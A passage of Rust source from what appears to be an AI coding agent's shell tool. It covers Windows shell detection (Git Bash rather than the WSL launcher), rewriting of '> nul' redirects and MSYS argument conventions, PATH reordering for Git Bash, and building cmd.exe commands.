/// filesystem (`/mnt/c` vs `C:\`), Linux `python`/`node` (not the user's Windows ones),
/// and a Windows `working_dir` it cannot `cd` into. Excluded from bash detection. Pure
/// path check so it is unit-testable off Windows.
///
/// ALSO excludes the App-Execution-Alias form: Win10/11 exposes WSL's `bash` as a 0-byte
/// reparse stub under `%LOCALAPPDATA%\Microsoft\WindowsApps\bash.exe`. `where bash` often
/// returns THAT first (WindowsApps sits on the user PATH ahead of System32) and it
/// `is_file()`, so without this it would be picked and launch WSL. Installing Docker
/// Desktop (WSL2 backend) enables the alias; a machine with no working distro then fails
/// every `bash -c`. A genuine Git Bash / MSYS2 is never under WindowsApps, so this is safe.
#[cfg_attr(not(windows), allow(dead_code))]
fn is_wsl_launcher(path: &std::path::Path) -> bool {
    let s = path.to_string_lossy().to_ascii_lowercase();
    s.contains(r"\windows\system32\")
        || s.contains(r"\windows\syswow64\")
        || s.contains(r"\windows\sysnative\")
        || s.contains(r"\windowsapps\")
}

/// Derive a Git for Windows `bash.exe` from a `git.exe` path. Git ships `git.exe` in
/// `<root>\cmd\` (and `<root>\bin\`) and `bash.exe` in `<root>\bin\`, so bash is the
/// grandparent of `git.exe` joined with `bin\bash.exe` (works for both layouts since `cmd`
/// and `bin` are siblings under the install root). This is how a Git install on a non-`C:`
/// drive is found when only `git` (not `bash`) is on PATH. Pure path arithmetic (no fs) so
/// it is unit-testable off Windows.
#[cfg_attr(not(windows), allow(dead_code))]
fn bash_beside_git(git_exe: &std::path::Path) -> Option<std::path::PathBuf> {
    let root = git_exe.parent()?.parent()?;
    Some(root.join("bin").join("bash.exe"))
}

/// Parse the install root out of `reg query HKLM\SOFTWARE\GitForWindows /v InstallPath`
/// output. The value line is `    InstallPath    REG_SZ    <path>`; everything after the
/// `REG_SZ` type token is the path (so paths containing spaces survive). Pure — testable
/// off Windows.
#[cfg_attr(not(windows), allow(dead_code))]
fn parse_reg_install_path(reg_stdout: &str) -> Option<&str> {
    reg_stdout.lines().find_map(|l| {
        l.split("REG_SZ")
            .nth(1)
            .map(str::trim)
            .filter(|s| !s.is_empty())
    })
}

/// Detect a Git Bash / MSYS2 bash on Windows. Checks PATH (`where bash`) then common
/// install locations. Deliberately EXCLUDES the WSL launcher (see `is_wsl_launcher`) —
/// only shells that inherit the Windows PATH and honor a Windows cwd are usable here.
/// Returns the resolved path so the caller can `Command::new(path)`; `None` if no usable
/// bash is available (cmd.exe fallback).
///
/// Cheap to call (one `where` + a few `stat`s); cached per-process via `std::sync::OnceLock`.
#[cfg(windows)]
fn detect_windows_bash() -> Option<std::path::PathBuf> {
    use std::sync::OnceLock;
    static CACHED: OnceLock<Option<std::path::PathBuf>> = OnceLock::new();
    CACHED
        .get_or_init(|| {
            // 1. PATH lookup via `where bash` (cmd.exe builtin, always available). SKIP the
            // WSL launcher — it is usually first on PATH but runs in the Linux distro.
            // CREATE_NO_WINDOW: this now runs at prompt-build time (to label the shell), so a
            // bare spawn would flash a console window on every launch (the daemon/headless
            // flicker class). Suppress it — one probe per process, cached below.
            let mut where_bash = std::process::Command::new("where");
            where_bash.arg("bash");
            crate::process_utils::suppress_console_window_sync(&mut where_bash);
            let where_out = where_bash.output();
            if let Ok(o) = where_out {
                if o.status.success() {
                    let txt = String::from_utf8_lossy(&o.stdout);
                    for line in txt.lines() {
                        let p = std::path::PathBuf::from(line.trim());
                        if p.is_file() && !is_wsl_launcher(&p) {
                            return Some(p);
                        }
                    }
                }
            }
            // 2. Derive from `git.exe` on PATH. Git for Windows installed ANYWHERE (incl. a
            // non-`C:` drive like `D:\program\git`) is found here even when its `bin\bash.exe`
            // is not on PATH — as long as `git` is (the common case). `bash.exe` lives beside
            // git under `<root>\bin`.
            let mut where_git = std::process::Command::new("where");
            where_git.arg("git");
            crate::process_utils::suppress_console_window_sync(&mut where_git);
            if let Ok(o) = where_git.output() {
                if o.status.success() {
                    let txt = String::from_utf8_lossy(&o.stdout);
                    for line in txt.lines() {
                        if let Some(b) = bash_beside_git(&std::path::PathBuf::from(line.trim())) {
                            if b.is_file() && !is_wsl_launcher(&b) {
                                return Some(b);
                            }
                        }
                    }
                }
            }
            // 3. `GIT_INSTALL_ROOT` env var (some setups export it) → `<root>\bin\bash.exe`.
            if let Ok(root) = std::env::var("GIT_INSTALL_ROOT") {
                let b = std::path::Path::new(&root).join("bin").join("bash.exe");
                if b.is_file() && !is_wsl_launcher(&b) {
                    return Some(b);
                }
            }
            // 4. Git for Windows registry `InstallPath` (a registered install on any drive).
            for key in [
                r"HKLM\SOFTWARE\GitForWindows",
                r"HKLM\SOFTWARE\WOW6432Node\GitForWindows",
            ] {
                // Suppress the console window like the `where` probes above — this path is
                // reached on eager (prompt-build) detection when NO bash/git is on PATH, i.e.
                // exactly the cmd.exe users, who would otherwise see a `reg` window flash.
                let mut reg = std::process::Command::new("reg");
                reg.args(["query", key, "/v", "InstallPath"]);
                crate::process_utils::suppress_console_window_sync(&mut reg);
                if let Ok(o) = reg.output() {
                    if o.status.success() {
                        let txt = String::from_utf8_lossy(&o.stdout);
                        if let Some(root) = parse_reg_install_path(&txt) {
                            let b = std::path::Path::new(root).join("bin").join("bash.exe");
                            if b.is_file() && !is_wsl_launcher(&b) {
                                return Some(b);
                            }
                        }
                    }
                }
            }
            // 5. Common install locations — Git for Windows / MSYS2 ONLY. Deliberately NOT
            // `System32\bash.exe` (WSL): see `is_wsl_launcher`.
            let candidates = [
                r"C:\Program Files\Git\bin\bash.exe",
                r"C:\Program Files (x86)\Git\bin\bash.exe",
                r"C:\msys64\usr\bin\bash.exe",
                r"C:\msys32\usr\bin\bash.exe",
            ];
            for c in candidates {
                let p = std::path::PathBuf::from(c);
                if p.is_file() && !is_wsl_launcher(&p) {
                    return Some(p);
                }
            }
            None
        })
        .clone()
}

/// Detect bash constructs that cmd.exe cannot interpret. When bash is absent and we must
/// fall back to cmd.exe, returning a clear error here (instead of letting cmd.exe silently
/// corrupt the script) lets the model rewrite instead of retrying blindly. Returns
/// `Some(reason)` when the command should NOT be routed through cmd.exe.
///
/// DELIBERATELY CONSERVATIVE — only flags constructs that cmd.exe provably mishandles AND
/// that a substring match rarely false-positives on. We do NOT flag bare `$VAR` (matches
/// ANY `$` — prices, regex, literals), backticks (markdown / commit messages), or bare
/// `<<` heredocs (bit-shift `1<<4`, C++ `cout <<`): the false-positive rate would block
/// valid cmd.exe commands. Those un-flagged constructs just fall through to cmd.exe
/// (mangled, as before this guard) rather than being hard-errored. `&&` / `||` chains and
/// `2>&1` work in cmd.exe and are left alone.
///
/// Pure / platform-independent so it is unit-testable off Windows.
#[cfg_attr(not(windows), allow(dead_code))]
fn unsupported_bash_construct(command: &str) -> Option<&'static str> {
    // Command substitution `$(...)` — cmd.exe has no `$()` syntax. (Small residual FP risk
    // on e.g. awk `$(NF)` passed to a child; accepted for the high value of this one.)
    if command.contains("$(") {
        return Some("command substitution `$(...)` — cmd.exe has no `$()` syntax");
    }
    // Here-string `<<<` — cmd.exe has no here-string.
    if command.contains("<<<") {
        return Some("here-string `<<<` — cmd.exe does not support here-strings");
    }
    // Process substitution `< <(...)` / `>(...)` — cmd.exe has no /dev/fd.
    if command.contains("< <(") || command.contains(">(") {
        return Some("process substitution `< <(...)` / `>(...)` — cmd.exe has no /dev/fd");
    }
    None
}

/// Rewrite a bash redirect whose target is the bare Windows device name `nul`
/// (case-insensitive) to `/dev/null`.
///
/// On Windows the `bash` tool routes through Git Bash / MSYS2 (see `build_command`), where
/// `nul` is NOT the null device — only `/dev/null` is. So the cmd.exe idiom `command > nul`
/// (which models reflexively emit to discard output) treats `nul` as a plain relative
/// filename and bash CREATES A REAL FILE named `nul` in the working directory. Worse, MSYS2
/// opens files via NT-native paths (`\??\…`), bypassing Win32's reserved-name guard, so the
/// file genuinely exists yet cannot be removed via Explorer or `del nul` (both re-apply the
/// Win32 guard and address the device) — it needs `del \\.\nul`. Users hit stray, undeletable
/// `nul` files. Rewriting the redirect target to `/dev/null` preserves the model's intent
/// (discard the stream) and never touches disk.
///
/// ONLY a `nul` that appears as a REDIRECT TARGET is rewritten. `echo nul`, `cat nul.txt`,
/// `grep nul file`, and any `nul` inside quotes are left untouched. Quote/escape state is
/// tracked so a `> nul` inside a string literal is preserved. Pure / platform-independent
/// (scans bytes; ASCII operators never collide with UTF-8 continuation bytes) so it is
/// unit-testable off Windows.
///
/// KNOWN LIMITATIONS (all deliberately accepted — the bash_suffix description warning is the
/// primary, robust mitigation; this rewrite is a best-effort safety net for the reflex idiom):
///   * Heredocs: a command containing `<<` is left ENTIRELY untouched, because a `> nul` in a
///     heredoc/here-string BODY may be literal content the model is writing verbatim (e.g. a
///     `.bat` where `nul` really IS the cmd.exe device). Skipping avoids silently corrupting
///     that content; the cost is that a genuine top-level `> nul` in the same command is not
///     rewritten (pre-fix stray-file behavior persists — a miss, never a new corruption).
///   * Not covered (rare, non-cmd idioms → at worst a stray file, same as before): the csh-style
///     `>& nul` dup form, `> nul` nested inside `"$(…)"`, the colon-device spelling `> nul:`,
///     and `< nul` input redirects. `[[ … > nul ]]` / `# comment > nul` are not distinguished
///     from redirects but are negligible in practice.
#[cfg_attr(not(windows), allow(dead_code))]
fn rewrite_nul_redirect(command: &str) -> Cow<'_, str> {
    let bytes = command.as_bytes();
    if !bytes.contains(&b'>') {
        return Cow::Borrowed(command); // no redirect operator ⇒ nothing to rewrite
    }
    // Heredoc / here-string present: `> nul` may live in a verbatim body (a `.bat` the model
    // is writing, where `nul` is the real cmd.exe device). Rewriting it would silently corrupt
    // that content, so bail entirely — a possible stray file is strictly better than mutating
    // data the user asked to write verbatim.
    if command.contains("<<") {
        return Cow::Borrowed(command);
    }
    // A `nul` redirect target ends at one of these (or end-of-string). A following `.`,
    // alnum, `_`, `/` etc. means it is `nul.txt` / `nully` / a path — NOT the bare device.
    fn is_boundary(next: Option<u8>) -> bool {
        match next {
            None => true,
            Some(b) => matches!(
                b,
                b' ' | b'\t' | b'\n' | b'\r' | b';' | b'&' | b'|' | b'<' | b'>' | b')' | b'`'
            ),
        }
    }
    let n = bytes.len();
    let mut result = String::new();
    let mut last_copied = 0usize; // command[..last_copied] has been flushed into `result`
    let mut changed = false;
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0;
    while i < n {
        let c = bytes[i];
        if in_single {
            if c == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            // Inside double quotes a backslash may escape the next byte (`\"`, `\\`).
            if c == b'\\' && i + 1 < n {
                i += 2;
                continue;
            }
            if c == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match c {
            b'\'' => {
                in_single = true;
                i += 1;
            }
            b'"' => {
                in_double = true;
                i += 1;
            }
            b'\\' if i + 1 < n => i += 2, // escaped char outside quotes — skip both
            b'>' => {
                // Consume the redirect operator: this `>` plus any immediately-following
                // `>` (append) / `|` (noclobber override). A leading fd (`2`, `&`) was
                // already emitted as an ordinary char before this `>`.
                let mut op_end = i + 1;
                while op_end < n && (bytes[op_end] == b'>' || bytes[op_end] == b'|') {
                    op_end += 1;
                }
                // Skip blanks between the operator and the target.
                let mut t = op_end;
                while t < n && (bytes[t] == b' ' || bytes[t] == b'\t') {
                    t += 1;
                }
                let is_nul = t + 3 <= n
                    && bytes[t].eq_ignore_ascii_case(&b'n')
                    && bytes[t + 1].eq_ignore_ascii_case(&b'u')
                    && bytes[t + 2].eq_ignore_ascii_case(&b'l')
                    && is_boundary(bytes.get(t + 3).copied());
                if is_nul {
                    // Flush everything up to (and including) the operator + blanks verbatim,
                    // then substitute the target.
                    result.push_str(&command[last_copied..t]);
                    result.push_str("/dev/null");
                    last_copied = t + 3;
                    changed = true;
                    i = t + 3;
                } else {
                    i = op_end; // not a nul target — resume scanning past the operator
                }
            }
            _ => i += 1,
        }
    }
    if !changed {
        return Cow::Borrowed(command);
    }
    result.push_str(&command[last_copied..]);
    Cow::Owned(result)
}

/// MSYS-convention ARGUMENT rewrites for the Windows Git Bash path.
///
/// `build_command` deliberately disables the MSYS argument conversion (the `/flags`
/// hardening), which leaves two common spellings broken when an ARGUMENT is consumed by a
/// native program. Both are rewritten here so neither the model nor the user has to know
/// the difference:
/// - `//X…` → `/X…`: the Git-Bash escape convention (`//F` used to arrive as `/F` because
///   the runtime folded the doubled slash).
/// - `/dev/null` → `NUL`: an MSYS tool wants `/dev/null`, but a NATIVE program resolves it
///   as `<drive>:\dev\null` — it fails (curl exit 23) or, worse, writes a REAL file.
///   Only NON-redirect tokens are rewritten (bash redirection handles `/dev/null` itself),
///   and only when the segment's program classifies as native: `NUL` is a plain filename to
///   an MSYS tool (`grep -f NUL` → "No such file or directory", verified).
///
/// Conservative by construction — single-quoted words, double-quoted words and
/// heredoc/here-string commands are left ENTIRELY alone (they may be literal payload), and
/// anything the classifier cannot place stays as written: a miss, never corruption.
#[cfg_attr(not(windows), allow(dead_code))]
fn rewrite_msys_arg_conventions<'a>(
    command: &'a str,
    git_root: Option<&std::path::Path>,
) -> Cow<'a, str> {
    let bytes = command.as_bytes();
    if command.contains("<<") || !bytes.contains(&b'/') {
        return Cow::Borrowed(command);
    }

    // Words that only ever lead to ANOTHER program — the real program is later, so a
    // classification here would be wrong. Leaving it unclassified means "no rewrite".
    const WRAPPERS: [&str; 7] = ["env", "command", "sudo", "time", "nohup", "nice", "xargs"];

    let n = bytes.len();
    let mut result = String::new();
    let mut last_copied = 0usize;
    let mut changed = false;
    let mut in_single = false;
    let mut in_double = false;
    let mut segment_program: Option<String> = None;
    let mut redirect_target_next = false;
    let mut i = 0usize;
    while i < n {
        let c = bytes[i];
        if in_single {
            if c == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if c == b'\\' && i + 1 < n {
                i += 2;
                continue;
            }
            if c == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match c {
            b'\'' => {
                in_single = true;
                i += 1;
            }
            b'"' => {
                in_double = true;
                i += 1;
            }
            b'\\' if i + 1 < n => i += 2,
            b';' | b'|' | b'&' | b'(' | b')' | b'{' | b'}' | b'\n' => {
                segment_program = None;
                redirect_target_next = false;
                i += 1;
            }
            b'<' | b'>' => {
                let mut op_end = i + 1;
                while op_end < n
                    && (bytes[op_end] == b'<' || bytes[op_end] == b'>' || bytes[op_end] == b'|')
                {
                    op_end += 1;
                }
                let mut t = op_end;
                while t < n && (bytes[t] == b' ' || bytes[t] == b'\t') {
                    t += 1;
                }
                redirect_target_next = true;
                i = t;
            }
            b' ' | b'\t' | b'\r' => i += 1,
            _ => {
                // A bare word (quotes are handled above, so a quote immediately ends it).
                let start = i;
                while i < n
                    && !matches!(
                        bytes[i],
                        b' ' | b'\t'
                            | b'\r'
                            | b'\n'
                            | b';'
                            | b'|'
                            | b'&'
                            | b'('
                            | b')'
                            | b'{'
                            | b'}'
                            | b'<'
                            | b'>'
                            | b'\''
                            | b'"'
                    )
                {
                    i += 1;
                }
                let word = &command[start..i];
                // `2>/dev/null`: the fd digits belong to the operator, not to a program.
                if word.bytes().all(|b| b.is_ascii_digit())
                    && matches!(bytes.get(i), Some(b'>') | Some(b'<'))
                {
                    continue;
                }
                if redirect_target_next {
                    redirect_target_next = false;
                    continue;
                }
                let is_first_word = segment_program.is_none();
                // Before the real program: wrapper OPTIONS (`env -i curl`) and env-style
                // ASSIGNMENTS (`env FOO=1 curl`) are not programs themselves — skipping them
                // keeps the classification pointed at the actual binary.
                let skippable_prefix = is_first_word
                    && (word.starts_with('-')
                        || word.find('=').is_some_and(|eq| {
                            eq > 0
                                && word[..eq]
                                    .chars()
                                    .all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
                        }));
                if is_first_word && !skippable_prefix && !WRAPPERS.contains(&word) {
                    segment_program = Some(word.to_owned());
                }
                let word_bytes = word.as_bytes();
                let doubled_switch = word_bytes.len() > 2
                    && word_bytes[0] == b'/'
                    && word_bytes[1] == b'/'
                    && word_bytes[2].is_ascii_alphabetic()
                    && !word[2..].contains('/');
                if doubled_switch {
                    result.push_str(&command[last_copied..start]);
                    result.push_str(&word[1..]);
                    last_copied = i;
                    changed = true;
                    continue;
                }
                if word == "/dev/null" {
                    let Some(program) = segment_program.as_deref() else {
                        continue;
                    };
                    if program_is_native_windows(program, git_root) == Some(true) {
                        result.push_str(&command[last_copied..start]);
                        result.push_str("NUL");
                        last_copied = i;
                        changed = true;
                    }
                }
            }
        }
    }
    if !changed {
        return Cow::Borrowed(command);
    }
    result.push_str(&command[last_copied..]);
    Cow::Owned(result)
}

/// Classify a command word as a native Windows binary (`Some(true)` → `NUL` is right for
/// it) or an MSYS tool (`Some(false)` → `/dev/null` is right). `None` = cannot tell.
///
/// The MSYS runtime ships its POSIX tool set under `<git_root>/usr/bin`, while the
/// mingw64/clang64/ucrt64 trees are NATIVE builds — that split is exactly the `NUL` vs
/// `/dev/null` split, and it is checkable from the shell's own Git root.
#[cfg_attr(not(windows), allow(dead_code))]
fn program_is_native_windows(program: &str, git_root: Option<&std::path::Path>) -> Option<bool> {
    let program = program.trim();
    if program.is_empty() {
        return None;
    }
    let lower = program.to_ascii_lowercase();
    if lower.starts_with('/') {
        if lower.starts_with("/usr/") || lower.starts_with("/bin/") {
            return Some(false);
        }
        if lower.starts_with("/mingw") || lower.starts_with("/clang") || lower.starts_with("/ucrt")
        {
            return Some(true);
        }
        return None;
    }
    if program.len() > 1 && program.as_bytes()[1] == b':' {
        return Some(true); // drive-letter path
    }
    if lower.contains('/') {
        return None; // some other POSIX-ish path
    }
    let root = git_root?;
    let name = if lower.ends_with(".exe") {
        lower.clone()
    } else {
        format!("{lower}.exe")
    };
    Some(!root.join("usr").join("bin").join(name).exists())
}

/// Win32 PATH surgery for Git Bash. String-based (not `std::path::Path`) so the
/// drive-letter layout can be unit-tested on Unix, where `\` is not a separator.
///
/// Output is always a Win32 environment block (`C:\...;C:\...`). `bash -c` does not
/// source `/etc/profile`, so Git's `/usr/bin` is inserted explicitly and MSYS converts
/// this block on startup. Only conflicting directories move:
///
/// 1. `Git\bin` of the bash we launch (`bash.exe` / `sh.exe`, no GNU `link.exe`)
/// 2. Entries that originally sat before the first System32 / SysWOW64 / Sysnative
/// 3. MSVC tool dirs already on PATH (so `link.exe` is the Microsoft linker)
/// 4. `Git\usr\bin`, then an existing `mingw64\bin`
/// 5. The System32 / SysWOW64 / Sysnative directories themselves
/// 6. Everything that was already after those system dirs (WindowsApps, cargo, …)
///
/// `System32\OpenSSH`, `Wbem`, and PowerShell stay in their original group: they do
/// not contain DOS `FIND.EXE` / `SORT.EXE`.
struct GitBashLayout {
    /// `...\Git\bin` when bash lives there. Absent for `...\usr\bin\bash.exe`, which
    /// also contains GNU `link.exe` and must not be prepended wholesale.
    git_bin: Option<String>,
    usr_bin: String,
    mingw_bin: String,
}

fn win_trim(path: &str) -> &str {
    path.trim().trim_matches('"').trim_end_matches(['\\', '/'])
}

fn win_file_name(path: &str) -> &str {
    let path = win_trim(path);
    path.rsplit(['\\', '/']).next().unwrap_or(path)
}

fn win_parent_owned(path: &str) -> Option<String> {
    let path = win_trim(path);
    let idx = path.rfind(['\\', '/'])?;
    let parent = win_trim(&path[..idx]);
    if parent.is_empty() {
        None
    } else {
        Some(parent.to_string())
    }
}

fn is_windows_drive_path(entry: &str) -> bool {
    let b = entry.as_bytes();
    b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':'
}

fn normalize_drive_slashes(entry: &str) -> String {
    let slash = entry.replace('/', "\\");
    let mut chars: Vec<char> = slash.chars().collect();
    if let Some(first) = chars.first_mut() {
        *first = first.to_ascii_uppercase();
    }
    while chars.len() > 3 && matches!(chars.last().copied(), Some('\\') | Some('/')) {
        chars.pop();
    }
    chars.into_iter().collect()
}

fn normalize_if_drive(path: &str) -> String {
    if is_windows_drive_path(path) {
        normalize_drive_slashes(path)
    } else {
        path.trim_end_matches(['\\', '/']).to_string()
    }
}

fn win_join(root: &str, parts: &[&str]) -> String {
    let mut out = root.trim_end_matches(['\\', '/']).to_string();
    for part in parts {
        out.push('\\');
        out.push_str(part);
    }
    out
}

fn git_layout_from_bash(bash: &str) -> Option<GitBashLayout> {
    let bash = win_trim(bash).to_string();
    let bin_dir = win_parent_owned(&bash)?;
    let bin_name = win_file_name(&bin_dir).to_string();
    let parent = win_parent_owned(&bin_dir)?;
    let parent_name = win_file_name(&parent).to_string();
    let root = if bin_name.eq_ignore_ascii_case("bin") || bin_name.eq_ignore_ascii_case("cmd") {
        if parent_name.eq_ignore_ascii_case("usr") {
            win_parent_owned(&parent)?
        } else {
            parent
        }
    } else {
        bin_dir.clone()
    };
    let root = normalize_if_drive(&root);
    // Only `Git\bin` is safe to pin first. `usr\bin\bash.exe` (MSYS2) shares a
    // directory with GNU `link.exe`.
    let git_bin =
        if bin_name.eq_ignore_ascii_case("bin") && !parent_name.eq_ignore_ascii_case("usr") {
            Some(normalize_if_drive(&bin_dir))
        } else {
            None
        };
    Some(GitBashLayout {
        git_bin,
        usr_bin: win_join(&root, &["usr", "bin"]),
        mingw_bin: win_join(&root, &["mingw64", "bin"]),
    })
}

fn map_msys_mount(entry: &str, root: &str) -> Option<String> {
    let norm = entry.trim_end_matches(['/', '\\']);
    let lower = norm.to_ascii_lowercase();
    if lower == "/usr/bin" || lower == "/bin" {
        return Some(win_join(root, &["usr", "bin"]));
    }
    if lower == "/mingw64/bin" {
        return Some(win_join(root, &["mingw64", "bin"]));
    }
    None
}

/// `/c/Windows/system32` → `C:\Windows\system32`. Drive-letter `C:\...` is not this form.
fn msys_drive_to_windows(entry: &str) -> Option<String> {
    let b = entry.as_bytes();
    if b.len() >= 2 && b[0] == b'/' && b[1].is_ascii_alphabetic() && (b.len() == 2 || b[2] == b'/')
    {
        let drive = (b[1] as char).to_ascii_uppercase();
        let rest = if b.len() > 3 { &entry[3..] } else { "" };
        if rest.is_empty() {
            return Some(format!("{drive}:\\"));
        }
        let rest = rest.trim_end_matches(['/', '\\']).replace('/', "\\");
        return Some(format!("{drive}:\\{rest}"));
    }
    None
}

fn normalize_path_entry(entry: &str, git_root: Option<&str>) -> String {
    let entry = entry.trim().trim_matches('"');
    let entry = entry.trim_end_matches(['\\', '/']);
    if entry.is_empty() {
        return String::new();
    }
    if is_windows_drive_path(entry) {
        return normalize_drive_slashes(entry);
    }
    if let Some(root) = git_root {
        if let Some(mapped) = map_msys_mount(entry, root) {
            return mapped;
        }
    }
    if let Some(win) = msys_drive_to_windows(entry) {
        return win;
    }
    entry.to_string()
}

/// MSYS lists (`/c/...:/usr/bin`) split on `:`. Win32 lists split on `;` only —
/// splitting a `C:\...` string on `:` shreds the drive letter.
fn split_path_entries(raw: &str) -> Vec<&str> {
    let raw = raw.trim();
    if raw.is_empty() {
        return Vec::new();
    }
    let parts: Vec<&str> = if raw.contains(';') {
        raw.split(';').collect()
    } else if is_msys_path_list(raw) {
        raw.split(':').collect()
    } else {
        vec![raw]
    };
    parts
        .into_iter()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect()
}

fn is_msys_path_list(raw: &str) -> bool {
    if raw.is_empty() || raw.contains('\\') || raw.contains(';') {
        return false;
    }
    let b = raw.as_bytes();
    if b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':' {
        return false;
    }
    raw.starts_with('/')
}

fn path_key(path: &str) -> String {
    path.replace('/', "\\").to_ascii_lowercase()
}

fn paths_equal(a: &str, b: &str) -> bool {
    path_key(a) == path_key(b)
}

fn is_named_child(path: &str, parent: &str, name: &str) -> bool {
    if !win_file_name(path).eq_ignore_ascii_case(name) {
        return false;
    }
    win_parent_owned(path)
        .map(|p| win_file_name(&p).eq_ignore_ascii_case(parent))
        .unwrap_or(false)
}

fn is_posix_usr_bin(path: &str) -> bool {
    let lower = path.trim_end_matches(['/', '\\']).to_ascii_lowercase();
    lower == "/usr/bin" || lower == "/bin" || is_named_child(path, "usr", "bin")
}

fn is_mingw64_bin(path: &str) -> bool {
    let lower = path.trim_end_matches(['/', '\\']).to_ascii_lowercase();
    lower == "/mingw64/bin" || is_named_child(path, "mingw64", "bin")
}

fn is_exact_system_dir(path: &str) -> bool {
    let name = win_file_name(path);
    name.eq_ignore_ascii_case("system32")
        || name.eq_ignore_ascii_case("syswow64")
        || name.eq_ignore_ascii_case("sysnative")
}

fn is_msvc_tools_dir(path: &str) -> bool {
    let lower = path.replace('/', "\\").to_ascii_lowercase();
    if lower.contains(r"\vc\tools\msvc\") && lower.contains(r"\bin\host") {
        return true;
    }
    let dir = std::path::Path::new(path);
    dir.join("cl.exe").is_file() && dir.join("link.exe").is_file()
}

fn push_unique(out: &mut Vec<String>, seen: &mut std::collections::HashSet<String>, entry: String) {
    if entry.is_empty() {
        return;
    }
    if seen.insert(path_key(&entry)) {
        out.push(entry);
    }
}

/// Layer a Windows or MSYS PATH for Git Bash without reordering unrelated tools.
///
/// `bash_path` is the `bash.exe` we spawn (`...\Git\bin\bash.exe` or
/// `...\usr\bin\bash.exe`). Result order is documented on `GitBashLayout`.
pub(crate) fn build_layered_windows_path(
    raw_path: &str,
    bash_path: Option<&std::path::Path>,
) -> String {
    let bash_str = bash_path.map(|p| p.to_string_lossy().into_owned());
    let layout = bash_str.as_deref().and_then(git_layout_from_bash);
    let git_root = layout.as_ref().and_then(|l| win_parent_owned(&l.usr_bin));
    let git_root = git_root.as_deref().and_then(win_parent_owned);

    let mut before = Vec::new();
    let mut after = Vec::new();
    let mut msvc = Vec::new();
    let mut usr_bins = Vec::new();
    let mut mingw_bins = Vec::new();
    let mut system_dirs = Vec::new();
    let mut past_system = false;

    if let Some(layout) = &layout {
        usr_bins.push(layout.usr_bin.clone());
        if std::path::Path::new(&layout.mingw_bin).is_dir() {
            mingw_bins.push(layout.mingw_bin.clone());
        }
    }

    for entry in split_path_entries(raw_path) {
        let entry = normalize_path_entry(entry, git_root.as_deref());
        if entry.is_empty() {
            continue;
        }
        if layout
            .as_ref()
            .and_then(|l| l.git_bin.as_deref())
            .is_some_and(|bin| paths_equal(&entry, bin))
        {
            continue;
        }
        if is_posix_usr_bin(&entry) {
            usr_bins.push(entry);
            continue;
        }
        if is_mingw64_bin(&entry) {
            mingw_bins.push(entry);
            continue;
        }
        if is_msvc_tools_dir(&entry) {
            msvc.push(entry);
            continue;
        }
        if is_exact_system_dir(&entry) {
            system_dirs.push(entry);
            past_system = true;
            continue;
        }
        if past_system {
            after.push(entry);
        } else {
            before.push(entry);
        }
    }

    let mut seen = std::collections::HashSet::new();
    let mut final_entries = Vec::new();
    if let Some(bin) = layout.as_ref().and_then(|l| l.git_bin.clone()) {
        push_unique(&mut final_entries, &mut seen, bin);
    }
    for entry in before
        .into_iter()
        .chain(msvc)
        .chain(usr_bins)
        .chain(mingw_bins)
        .chain(system_dirs)
        .chain(after)
    {
        push_unique(&mut final_entries, &mut seen, entry);
    }
    // Win32 `CreateProcess` environment block. Not `std::env::join_paths`, which
    // would emit `:` on a Unix test host.
    final_entries.join(";")
}

/// Windows shell selection. Returns `Ok(Command)` ready to spawn, or `Err(reason)` when
/// the command contains bash constructs that neither bash (absent) nor cmd.exe can handle
/// safely — the caller surfaces that as a clear tool error so the model can rewrite.
#[cfg(windows)]
fn build_cmd_command(command: &str) -> tokio::process::Command {
    let command = crate::process_utils::rewrite_python3_for_windows_shell(command);
    let mut cmd = tokio::process::Command::new("cmd.exe");
    // 禁用注册表 AutoRun，避免普通用户本机 Conda/Clink 等全局自启脚本污染输出或挂起
    cmd.arg("/D").arg("/C");
    cmd.as_std_mut().raw_arg(&command);
    apply_shell_env(&mut cmd);
    apply_jeikcode_home_win(&mut cmd);
    cmd
}

#[cfg(all(test, windows))]
#[test]
fn build_cmd_command_uses_disable_autorun_and_skips_bash_env() {
    let cmd = build_cmd_command("echo ok");
    let args: Vec<_> = cmd.as_std().get_args().collect();
    assert!(args.len() >= 2);
    assert_eq!(args[0], "/D");
    assert_eq!(args[1], "/C");
    assert!(!cmd.as_std().get_envs().any(|(k, _)| k == "BASH_ENV"));
}

#[cfg(windows)]
fn build_command(command: &str, shell_mode: ShellMode) -> Result<tokio::process::Command, String> {
    build_command_with_temp(command, shell_mode, false).map(|(cmd, _)| cmd)
}

#[cfg(windows)]
fn build_command_with_temp(
    command: &str,
    shell_mode: ShellMode,
    allow_temp_script: bool,
) -> Result<(tokio::process::Command, Option<TempScriptGuard>), String> {
    let command = command.replace("\r\n", "\n").replace('\r', "\n");
    if shell_mode == ShellMode::Powershell {
        return Ok((build_powershell_command(&command), None));
    }
    if shell_mode == ShellMode::Cmd {
        return Ok((build_cmd_command(&command), None));
    }
    if let Some(bash) = detect_windows_bash() {
        // Bash available (Git Bash / WSL / MSYS2) — route through it, unifying with
        // the Unix path. `bash -c "<script>"` honors bash quoting exactly as the model
        // expects; no silent corruption of `$()`, inline Python, or multi-line strings.
        // Rewrite the cmd.exe idiom `> nul` → `> /dev/null` first: under Git Bash `nul`
        // is a plain filename, so `> nul` would create a stray, undeletable `nul` file in
        // the cwd (see `rewrite_nul_redirect`).
        let command = rewrite_nul_redirect(&command);
        // Fold the Git-Bash `//X` convention and give a native program's own output argument
        // a working discard target (`/dev/null` → `NUL`) — the run-time conversion that used
        // to do this is deliberately disabled. See `rewrite_msys_arg_conventions`.
        let git_root = std::path::Path::new(&bash)
            .parent()
            .and_then(|p| p.parent())
            .map(std::path::Path::to_path_buf);
        let command = rewrite_msys_arg_conventions(command.as_ref(), git_root.as_deref());
        let command = crate::process_utils::rewrite_python3_for_windows_shell(command.as_ref());
        let command = crate::process_utils::escape_unquoted_backticks_in_inline_script(&command)
            .unwrap_or(command);
        let (command, inline_envs) = crate::process_utils::extract_inline_scripts_to_env(&command);
        let mut cmd = tokio::process::Command::new(&bash);
